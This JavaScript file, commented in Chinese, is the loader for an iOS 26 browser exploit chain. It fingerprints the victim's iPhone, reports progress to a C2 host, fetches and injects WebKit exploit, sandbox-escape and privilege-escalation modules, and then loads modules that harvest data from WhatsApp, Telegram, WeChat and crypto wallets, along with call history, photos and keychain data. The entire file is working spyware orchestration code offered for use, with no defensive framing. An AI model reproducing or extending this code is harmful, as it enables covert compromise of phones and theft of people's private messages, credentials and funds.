/**
 * liangri_26/loader.js — iOS 26.x 链编排器
 * 神的海鸥iOS v5 | 林北 2026-08-08 重建
 *
 * iOS 26 变化预估:
 *   - Darwin 26.x 内核, 新内存管理 (kalloc_type 进一步隔离)
 *   - PAC: 可能新增 key 寄存器, 需要针对性 gadget scan
 *   - IOKit: 服务白名单持续收紧, IOSurface 路径可能关闭
 *   - WebKit: StructureID 随机化增强, JIT 编译器更新
 *
 * 策略: liangri Coruna (主) → DarkSword 编排器 → mos0027 保底 → 浏览器兜底
 * 父页 b.html 并行: nextgen + godkiller (竞品同源三路)
 * A18Pro+ 跳过 Coruna 直走 DarkSword (蓝鸟 PAC/JOP/CFI 冲突已知)
 */
(function() {
  'use strict';
  var LOG_HOST = (typeof globalThis.apiBase !== 'undefined' ? globalThis.apiBase : 'https://c2.d.com');
  var C2 = (typeof globalThis.localHost !== 'undefined' ? globalThis.localHost : 'https://c2.d.com');
  var START = Date.now();

  // 锁死链槽位
  globalThis.CHAIN_SLOT = 'liangri_26';
  globalThis.desiredHost = C2;

  // ── 环境指纹 ──
  var ua = navigator.userAgent || '';
  var parsed = (typeof globalThis.parseIOSVersionFromUA === 'function')
    ? globalThis.parseIOSVersionFromUA(ua)
    : null;
  if (!parsed) {
    var _m = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i) || ua.match(/CPU OS (\d+)[._](\d+)/i);
    parsed = _m ? [parseInt(_m[1], 10), parseInt(_m[2], 10)] : null;
  }
  if (!parsed) { window.location.replace((globalThis.C10_ROOT || '../../') + '404.html'); return; }
  var MAJOR = parsed[0], MINOR = parsed[1];
  var ios_version = [MAJOR, MINOR];
  var version_str = MAJOR + ',' + MINOR;

  // ── 型号 ──
  var MODEL = 'unknown';
  var mm = ua.match(/iPhone(\d+,\d+)/);
  if (mm) MODEL = 'iPhone' + mm[1];
  else {
    mm = ua.match(/FBDV\/iPhone(\d+,\d+)/);
    if (mm) MODEL = 'iPhone' + mm[1];
  }

  function chipFromModel(modelStr) {
    var m = (modelStr || '').match(/iPhone(\d+),/);
    if (!m) return null;
    var gen = parseInt(m[1], 10);
    if (gen >= 18) return 'A19Pro';
    if (gen >= 17) return 'A18Pro';
    if (gen >= 16) return 'A17Pro';
    if (gen >= 15) return 'A16';
    if (gen >= 14) return 'A15';
    return 'A14-';
  }

  // ── 芯片指纹 (UA 型号优先, WebGL 补充; 隐藏 iframe 里 WebGL 常不可用) ──
  var CHIP = chipFromModel(MODEL) || 'A14-';
  try {
    var canvas = document.createElement('canvas');
    var gl = canvas.getContext('webgl');
    if (gl) {
      var di = gl.getExtension('WEBGL_debug_renderer_info');
      if (di) {
        var gpu = gl.getParameter(di.UNMASKED_RENDERER_WEBGL) || '';
        if (/A19 Pro|A19/.test(gpu)) CHIP = 'A19Pro';
        else if (/A18 Pro/.test(gpu)) CHIP = 'A18Pro';
        else if (/A18/.test(gpu)) CHIP = 'A18';
        else if (/A17 Pro/.test(gpu)) CHIP = 'A17Pro';
        else if (/A16/.test(gpu)) CHIP = 'A16';
        else if (/A15/.test(gpu)) CHIP = 'A15';
      }
    }
  } catch(e) {}

  function shouldSkipCoruna() {
    if (CHIP === 'A19Pro' || CHIP === 'A18Pro' || CHIP === 'A18') return true;
    if (/iPhone1[789],/.test(MODEL)) return true;
    return false;
  }

  function refreshChipFromModel() {
    var fromModel = chipFromModel(MODEL);
    if (fromModel) CHIP = fromModel;
  }

  // iOS 26 build profile — DarkSword 回退链必需（rce_module_26 / worker / sbx / kernel_priv）
  var _iosProfile = null;
  if (MAJOR === 26 && typeof globalThis.loadIOSBuildProfile === 'function') {
    _iosProfile = globalThis.loadIOSBuildProfile(ios_version);
    if (_iosProfile) {
      if (MODEL === 'unknown' && _iosProfile.device) MODEL = _iosProfile.device;
      if (typeof globalThis.IOS_BUILD_ID === 'undefined' && _iosProfile.build) {
        globalThis.IOS_BUILD_ID = _iosProfile.build;
      }
      refreshChipFromModel();
    }
  }

  // ── 工具函数 ──
  function L(tag, msg) {
    try { new Image().src = LOG_HOST + '/api/log?id=0&text=' + encodeURIComponent('liangri_26|' + version_str + '|' + CHIP + '|' + tag + (msg ? '|' + msg : '')); } catch(e) {}
  }

  function getJS(url) {
    try {
      var x = new XMLHttpRequest();
      x.open('GET', url + (url.indexOf('?') >= 0 ? '&' : '?') + Date.now(), false);
      x.setRequestHeader('Cache-Control', 'no-cache, no-store');
      x.setRequestHeader('Pragma', 'no-cache');
      x.send(null);
      return x.status === 200 ? x.responseText : null;
    } catch(e) { return null; }
  }

  function inject(code, tag) {
    try {
      var s = document.createElement('script');
      s.textContent = code;
      document.head.appendChild(s);
      if (tag) L('inj', tag);
      return true;
    } catch(e) { L('inj_err', (tag || '') + ':' + (e.message || '').slice(0, 60)); return false; }
  }

  function hasRealPrimitives() {
    if (typeof globalThis.hasRealIOS26Primitives === 'function') {
      return globalThis.hasRealIOS26Primitives();
    }
    if (globalThis.ios26_fcall_ready === true && typeof globalThis.fcall === 'function') return true;
    if (window.__coruna_ready === 1 && window.p && typeof window.p.fcall === 'function' && typeof window.p.read64 === 'function') {
      try { window.p.read64(0n); return true; } catch (e) { return false; }
    }
    if (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function') return true;
    if (typeof execShell === 'function' && typeof nativeExecShell === 'function') return true;
    return false;
  }

  function loadIOS26Support() {
    var support = ['ios26_webcore.js', 'ios26_scribble.js', 'ios26_primitives.js'];
    for (var si = 0; si < support.length; si++) {
      var sc = getJS('/client/' + support[si]);
      if (sc && sc.length > 100) inject(sc, support[si]);
    }
  }

  function tryUAF43529() {
    if (MAJOR !== 26 || MINOR > 1) return;
    L('uaf43529', 'attempt');
    var uaf = getJS('/client/webkit_uaf_CVE-2025-43529.js');
    if (!uaf || uaf.length < 500) { L('uaf43529', 'missing'); return; }
    inject(uaf, 'uaf43529');
    try {
      if (typeof globalThis.CVE_2025_43529_Exploit !== 'undefined' && CVE_2025_43529_Exploit.init()) {
        var prims = CVE_2025_43529_Exploit.getPrimitives();
        if (typeof globalThis.publishIOS26Primitives === 'function') {
          var pub = globalThis.publishIOS26Primitives(prims, 'uaf43529');
          L('uaf43529', pub && pub.success ? 'ok' : 'publish_fail');
        }
      } else {
        L('uaf43529', 'init_fail');
      }
    } catch (e) { L('uaf43529_err', (e.message || '').slice(0, 60)); }
  }

  function mergeStage1Offsets(raw) {
    if (typeof globalThis.mergeIOS26WorkerOffsets === 'function') {
      return globalThis.mergeIOS26WorkerOffsets(raw.offsets || raw, raw.gadgets || globalThis.ios26_gadgets || {});
    }
    return raw.offsets || raw;
  }

  function serializeOffsetsForWorker(offsets) {
    var out = {};
    if (!offsets || typeof offsets !== 'object') return out;
    for (var k in offsets) {
      if (!Object.prototype.hasOwnProperty.call(offsets, k)) continue;
      var v = offsets[k];
      if (v === null || v === undefined) continue;
      if (typeof v === 'bigint') out[k] = '0x' + v.toString(16);
      else out[k] = String(v);
    }
    return out;
  }

  function assetBaseForWorker() {
    try {
      var root = globalThis.C10_ROOT || '../../';
      if (root.charAt(0) === '/') return location.origin.replace(/\/$/, '') + root.replace(/\/$/, '');
      var abs = new URL(root, location.href);
      return abs.origin + abs.pathname.replace(/\/$/, '');
    } catch (e) {
      return String(C2 || location.origin).replace(/\/$/, '');
    }
  }

  // ── Coruna/Fq2t1 状态 ──
  var _corunaDone = false, _corunaSuccess = false, _corunaTimer = null;
  var _darkSwordStarted = false;
  var _browserHarvestFired = false;

  L('gate', 'start:' + MODEL);
  if (_iosProfile) {
    L('profile', (_iosProfile.build || _iosProfile.ios || 'ok') + '|' + MODEL);
  } else if (MAJOR === 26) {
    L('profile', 'missing');
  }

  // ═══════════════════════════════════════════════════════════════
  // CORUNA 引擎 (iOS 26 兼容模式)
  // ═══════════════════════════════════════════════════════════════
  function runCoruna26() {
    L('coruna', 'attempt');

    // 加载 preload (最新版本, 含 iOS 26 偏移后备)
    var preload = null;
    var preloadVersions = ['preload_v25_final.js', 'preload_v24_final.js', 'preload_v20_final.js'];
    for (var pv = 0; pv < preloadVersions.length; pv++) {
      preload = getJS('/chains/liangri/' + preloadVersions[pv]);
      if (preload) {
        inject(preload, 'preload:' + preloadVersions[pv]);
        L('preload', preloadVersions[pv] + ':' + preload.length + 'b');
        break;
      }
    }
    if (!preload) { L('preload', 'all_missing'); return false; }

    // 加载 Coruna 融合引擎
    var coruna = getJS('/chains/liangri/coruna_combined.js');
    if (!coruna) { L('coruna', 'engine_missing'); return false; }
    inject(coruna, 'coruna:' + coruna.length + 'b');

    // 辅助模块
    try { var ph = getJS('/chains/liangri/physoob_v2.js'); if (ph) inject(ph, 'physoob'); } catch(e) {}
    try { var m = getJS('/chains/liangri/m.js'); if (m) inject(m, 'm'); } catch(e) {}
    try { var m6 = getJS('/chains/liangri/m6.js'); if (m6) inject(m6, 'm6'); } catch(e) {}

    // 预加载 Fq2t1
    var fq2t1 = getJS('/chains/liangri/fq2t1_combined.js');
    if (fq2t1) L('fq2t1', 'preloaded:' + fq2t1.length + 'b');

    if (typeof globalThis.coruna_run !== 'function') { L('coruna', 'no_entry'); return false; }

    // 90秒超时 (iOS 26 设备快, 给更长时间应对新mitigation)
    _corunaTimer = setTimeout(function() {
      if (_corunaDone) return;
      _corunaDone = true;
      L('coruna', 'timeout_90s|' + (Date.now() - START) + 'ms');
      tryDarkSword26();
    }, 90000);
    L('coruna', 'timer_armed|90s');

    // 启动 Coruna (iOS 26 参数)
    try {
      L('coruna', 'run_invoke');
      globalThis.coruna_run({
        begin: Date.now(), origin: C2, ios_version: ios_version,
        is_ipad: /iPad/.test(ua),
        offsets: (typeof offsets !== 'undefined' ? offsets : {}),
        slide: (typeof slide !== 'undefined' ? slide : 0),
        chipset: CHIP, device_model: MODEL,
        desiredHost: C2, SERVER_LOG: true,
        _log: L,
        _ios_version_major: 26,
        _extended_timeout: true,
        _pac_extended_scan: true,       // iOS 26 可能有新 PAC key
        _iokit_extended_probe: true     // IOSurface 可能关闭, 尝试备用服务
      }).then(function(result) {
        if (_corunaDone) return;
        clearTimeout(_corunaTimer);
        _corunaDone = true;

        if (result && result.success) {
          _corunaSuccess = true;
          L('coruna', 'success|' + (Date.now() - START) + 'ms');
          pollForPrimitives(function() { runSBXChain26(); }, function() { tryDarkSword26(); });
        } else {
          var errMsg = (result && result.error) ? String(result.error).slice(0, 60) : 'unknown';
          L('coruna', 'fail|' + errMsg + '|' + (Date.now() - START) + 'ms');
          tryDarkSword26();
        }
      }).catch(function(e) {
        if (_corunaDone) return;
        clearTimeout(_corunaTimer);
        _corunaDone = true;
        L('coruna_err', (e.message || '').slice(0, 80));

        if (hasRealPrimitives()) { _corunaSuccess = true; runSBXChain26(); }
        else { tryDarkSword26(); }
      });
    } catch(e) { L('coruna_launch_err', (e.message||'').slice(0,60)); return false; }
    return true;
  }

  // ── 原语轮询 (共用) ──
  function pollForPrimitives(onReady, onTimeout, maxTries) {
    if (!maxTries) maxTries = 40;  // 40 * 250ms = 10s
    var n = 0;
    var id = setInterval(function() {
      n++;
      if (hasRealPrimitives()) { clearInterval(id); onReady(); }
      else if (n >= maxTries) { clearInterval(id); onTimeout(); }
    }, 250);
  }

  // ═══════════════════════════════════════════════════════════════
  // DARKSWORD 编排器
  // ═══════════════════════════════════════════════════════════════
  function collectIOS26Stage1Payload(ver) {
    var payload = null;
    if (typeof globalThis.getIOS26BuildArtifacts === 'function') {
      var art = globalThis.getIOS26BuildArtifacts(ver);
      if (art && art.ok) {
        payload = {
          offsets: art.offsets,
          dyld: art.dyld,
          symbols: art.symbols || {},
          gadgets: art.gadgets || {}
        };
      }
    }
    if (!payload && globalThis.ios26_offsets && globalThis.ios26_dyld) {
      payload = {
        offsets: globalThis.ios26_offsets,
        dyld: globalThis.ios26_dyld,
        symbols: globalThis.ios26_symbols || {},
        gadgets: globalThis.ios26_gadgets || {}
      };
    }
    return payload;
  }

  function postIOS26Stage1(dsWorker) {
    var ver = MAJOR + '.' + MINOR;
    var mainInit = null;
    if (typeof globalThis.initIOS26RCE === 'function') {
      try { mainInit = globalThis.initIOS26RCE(ver); } catch (e) {
        mainInit = { success: false, error: (e.message || 'init_exception').slice(0, 60) };
      }
    }
    var payload = collectIOS26Stage1Payload(ver);
    if (!payload || !payload.offsets || !payload.dyld || !payload.gadgets) {
      L('ds26_worker', 'stage1_blocked|no_profile');
      return;
    }
    var mergedOffsets = mergeStage1Offsets({ offsets: payload.offsets, gadgets: payload.gadgets });
    dsWorker.postMessage({
      type: 'stage1_ios26',
      desiredHost: C2,
      logHost: LOG_HOST,
      assetBase: assetBaseForWorker(),
      randomValues: new Uint32Array(32),
      SERVER_LOG: true,
      ios26_offsets: serializeOffsetsForWorker(mergedOffsets),
      ios26_dyld: payload.dyld,
      ios26_symbols: payload.symbols,
      ios26_gadgets: payload.gadgets
    });
    if (mainInit && mainInit.success) {
      L('ds26_worker', 'stage1_posted|main_ok');
    } else {
      var skip = (mainInit && mainInit.error) ? String(mainInit.error) : 'worker_only';
      L('ds26_worker', 'stage1_posted|worker_primitives|' + skip.slice(0, 40));
    }
  }

  function bootDarkSword26Worker() {
    var dsWorker = null;
    var dsIframe = null;
    var dlopenWorkers = [];
    var dlopenWorkerUrl = null;

    function ensureDlopenWorkers() {
      if (!dlopenWorkerUrl) {
        var dlopenCode = '(()=>{var _g0,_g1;self.onmessage=function(e){var d=e.data||{};switch(d.type){case"init":var c=new OffscreenCanvas(1,1);try{globalThis[0]=d.data;}catch(ex){_g0=d.data;}createImageBitmap(c).then(function(b){try{globalThis[1]=b;}catch(ex2){_g1=b;}self.postMessage(null);});break;case"dlopen":try{if(globalThis[1])globalThis[1].close();else if(_g1)_g1.close();}catch(ex3){}break;}}};})();';
        dlopenWorkerUrl = URL.createObjectURL(new Blob([dlopenCode], { type: 'application/javascript' }));
      }
      if (dlopenWorkers.length >= 2) return Promise.resolve();
      dlopenWorkers = [];
      var chain = Promise.resolve();
      for (var i = 1; i <= 2; i++) {
        (function (idx) {
          chain = chain.then(function () {
            return new Promise(function (resolve) {
              var dw = new Worker(dlopenWorkerUrl);
              dw.onmessage = function () { resolve(); };
              dw.postMessage({ type: 'init', data: 286331153 * idx });
              dlopenWorkers.push(dw);
            });
          });
        })(i);
      }
      return chain;
    }

    function ensureSignIframe() {
      if (dsIframe) return dsIframe;
      dsIframe = document.createElement('iframe');
      dsIframe.srcdoc = '';
      dsIframe.style.cssText = 'height:0;width:0;border:0;opacity:0';
      document.body.appendChild(dsIframe);
      return dsIframe;
    }

    try {
      var wc = getJS('/client/rce_worker_26.js');
      if (!wc || wc.length < 500) { L('ds26_worker', 'missing'); return; }
      if (wc.indexOf('ios26_worker|v2|ready') < 0) { L('ds26_worker', 'warn_old_worker_blob'); }
      var blob = new Blob([wc], { type: 'application/javascript' });
      dsWorker = new Worker(URL.createObjectURL(blob));
      L('ds26_worker', 'worker_created');
      dsWorker.onerror = function (err) {
        L('ds26_worker', 'onerror|' + String(err && err.message || 'worker_error').slice(0, 60));
      };
      dsWorker.onmessage = function (ev) {
        var d = ev.data || {};
        if (d.type === 'prepare_dlopen_workers') {
          ensureDlopenWorkers().then(function () {
            dsWorker.postMessage({ type: 'dlopen_workers_prepared' });
            L('ds26_worker', 'dlopen_ready');
          }).catch(function () { L('ds26_worker', 'dlopen_fail'); });
        } else if (d.type === 'trigger_dlopen1') {
          if (dlopenWorkers[0]) dlopenWorkers[0].postMessage({ type: 'dlopen' });
          dsWorker.postMessage({ type: 'check_dlopen1' });
          L('ds26_worker', 'dlopen1');
        } else if (d.type === 'trigger_dlopen2') {
          if (dlopenWorkers[1]) dlopenWorkers[1].postMessage({ type: 'dlopen' });
          dsWorker.postMessage({ type: 'check_dlopen2' });
          L('ds26_worker', 'dlopen2');
        } else if (d.type === 'sign_pointers') {
          try { ensureSignIframe().contentDocument.write('1'); } catch (e) {}
          dsWorker.postMessage({ type: 'setup_fcall_26' });
        } else if (d.type === 'slow_fcall') {
          try { ensureSignIframe().contentDocument.write('1'); } catch (e) {}
          dsWorker.postMessage({ type: 'slow_fcall_done' });
        } else if (d.type === 'fcall_ready') {
          globalThis.ios26_fcall_ready = true;
          globalThis.ios26_worker_status = { success: true, stage: 'fcall_ready' };
          L('ds26_worker', 'fcall_ready|worker_sbx_running');
        } else if (d.type === 'ios26_worker_failed') {
          globalThis.ios26_worker_status = { success: false, reason: d.reason || 'worker_failed' };
          L('ds26_worker', 'fail|' + String(d.reason || 'worker_failed').slice(0, 60));
          if (!hasRealPrimitives()) loadMos0027Fallback();
        } else if (d.type === 'redirect') {
          L('ds26_worker', 'redirect|worker_sbx_done');
          globalThis._HARVEST_READY = true;
          injectHarvestModules26();
        }
      };
      postIOS26Stage1(dsWorker);
    } catch (e) { L('ds26_worker_err', (e.message || '').slice(0, 60)); }
  }

  function tryDarkSword26() {
    if (_darkSwordStarted) return;
    _darkSwordStarted = true;
    L('darksword', 'start');

    var modules = [
      'ios26_webcore.js',
      'ios26_scribble.js',
      'ios26_primitives.js',
      'rce_module.js',
      'rce_module_26.js',
      'exploit_selector.js',
      'fallback_executor.js',
      'plugin_loader.js',
      'exploit_registry.js',
      'attack_chain_orchestrator.js'
    ];

    var loaded = 0;
    (function loadNext(idx) {
      if (idx >= modules.length) {
        L('darksword', 'loaded:' + loaded + '/' + modules.length);
        if (typeof AttackChainOrchestrator !== 'undefined') {
          try {
            AttackChainOrchestrator.init();
            bootDarkSword26Worker();
            L('darksword', 'started');

            var checkN = 0;
            var checkId = setInterval(function() {
              checkN++;
              if (hasRealPrimitives()) {
                clearInterval(checkId);
                L('darksword', 'validated:' + checkN);
                runSBXChain26();
              } else if (checkN > 120) {
                clearInterval(checkId);
                L('darksword', 'timeout');
                loadMos0027Fallback();
              }
            }, 1000);
          } catch(e) { L('darksword_err', (e.message||'').slice(0,60)); loadMos0027Fallback(); }
        } else { L('darksword', 'missing'); loadMos0027Fallback(); }
        return;
      }
      var code = getJS('/client/' + modules[idx]);
      if (code && code.length > 100) { inject(code, modules[idx]); loaded++; }
      setTimeout(function() { loadNext(idx + 1); }, 200);
    })(0);
  }

  // ═══════════════════════════════════════════════════════════════
  // MOS0027 SDK 保底
  // ═══════════════════════════════════════════════════════════════
  function loadMos0027Fallback() {
    L('mos0027', 'fallback_start');
    try {
      var s = document.createElement('script');
      s.src = '/client/mos0027_harvest_boot.js?_=' + Date.now();
      document.head.appendChild(s);
      L('mos0027', 'booted');
    } catch(e) { L('mos0027_err', (e.message||'').slice(0,60)); fireBrowserHarvest26(); }

    // 60s 后如果还没收割, 浏览器兜底
    setTimeout(function() {
      var hasP = !!(typeof execShell === 'function') || !!(typeof nativeExecShell === 'function');
      if (!hasP) fireBrowserHarvest26();
    }, 60000);
  }

  // ═══════════════════════════════════════════════════════════════
  // SBX + PE + 收割链
  // ═══════════════════════════════════════════════════════════════
  function runSBXChain26() {
    if (!hasRealPrimitives()) {
      L('sbx', 'blocked_no_primitives');
      if (!_darkSwordStarted) tryDarkSword26();
      return;
    }
    L('sbx', 'chain_start');

    if (!globalThis.fcall && window.p && typeof window.p.fcall === 'function') {
      globalThis.fcall = function() { return window.p.fcall.apply(window.p, arguments); };
    }

    // kchain 沙箱逃逸桥接
    try {
      var kc = getJS('/client/kchain_escape.js');
      if (kc) {
        inject(kc, 'kchain:' + kc.length + 'b');
        if (typeof globalThis._kchainHookExit === 'function') globalThis._kchainHookExit();
        L('kchain', 'ok');
      }
    } catch(e) { L('kchain_err', (e.message||'').slice(0,60)); }

    // pe_main
    try {
      var pe = getJS('/pe_main.js');
      if (pe) { inject(pe, 'pe:784k'); L('pe', 'ok'); }
      else L('pe', 'missing');
    } catch(e) { L('pe_err', (e.message||'').slice(0,60)); }

    // 沙箱逃逸执行 (给 pe_main 10s 初始化)
    setTimeout(function() {
      try {
        if (typeof globalThis._kchainEscape === 'function') {
          var escOk = globalThis._kchainEscape();
          L('esc', escOk ? 'ok' : 'fail');
          if (typeof globalThis._kchainExec === 'function') {
            globalThis.nativeExecShell = globalThis._kchainExec;
            globalThis.nativeReadFile = globalThis._kchainReadFile;
            globalThis.execShell = globalThis._kchainExec;
            globalThis.readFile = globalThis._kchainReadFile;
          }
        }
      } catch(e) { L('esc_err', (e.message||'').slice(0,60)); }
      injectHarvestModules26();
    }, 10000);
  }

  function injectHarvestModules26() {
    L('harvest', 'start');
    var mods = [
      'kchain_escape.js', 'native_bridge_universal.js',
      'ghb_wa_native_harvest.js', 'ghb_tg_native_harvest.js',
      'ghb_crypto_native_harvest.js', 'ghb_browser_full_harvest.js',
      'ghb_media_native_harvest.js', 'ghb_telegram_precise.js',
      'ghb_whatsapp_precise.js', 'ghb_wechat_harvest.js',
      'ghb_douyin_harvest.js', 'ghb_callhistory_harvest.js',
      'ghb_photos_10.js', 'ghb_privacy_files.js', 'beacon.js', 'beacon_poll.js'
    ];
    var count = 0;
    for (var i = 0; i < mods.length; i++) {
      try {
        var code = getJS('/client/' + mods[i]);
        if (code && code.length > 50) { inject(code, 'hv:' + mods[i].split('.')[0]); count++; }
      } catch(e) {}
    }
    L('harvest', 'done:' + count + '/' + mods.length);
  }

  // ═══════════════════════════════════════════════════════════════
  // 浏览器兜底收割 (所有内核路径失败的最后一搏)
  // ═══════════════════════════════════════════════════════════════
  function fireBrowserHarvest26() {
    if (_browserHarvestFired) return;
    _browserHarvestFired = true;
    L('browser', 'last_resort');

    var mods = ['ghb_browser_full_harvest.js', 'ghb_wa_tg_webview_creds.js', 'kkeychain_dump.js'];
    for (var i = 0; i < mods.length; i++) {
      try {
        var s = document.createElement('script');
        s.src = '/client/' + mods[i] + '?_=' + Date.now();
        document.head.appendChild(s);
      } catch(e) {}
    }
    L('browser', 'done');
  }

  // ═══════════════════════════════════════════════════════════════
  // 主流程: 芯片门控 → Coruna → Fq2t1 → DarkSword → mos0027 → 浏览器
  // ═══════════════════════════════════════════════════════════════

  loadIOS26Support();
  setTimeout(function () { tryUAF43529(); }, 100);

  // A18+ / iPhone16+ 跳过 Coruna (蓝鸟 PAC/JOP/CFI 冲突已知)
  if (shouldSkipCoruna()) {
    L('gate', 'skip_coruna:' + CHIP + '|' + MODEL);
    setTimeout(function() { tryDarkSword26(); }, 500);
  } else {
    var started = runCoruna26();
    if (!started) {
      L('gate', 'coruna_not_started');
      setTimeout(function() { tryDarkSword26(); }, 500);
    }
  }
})();
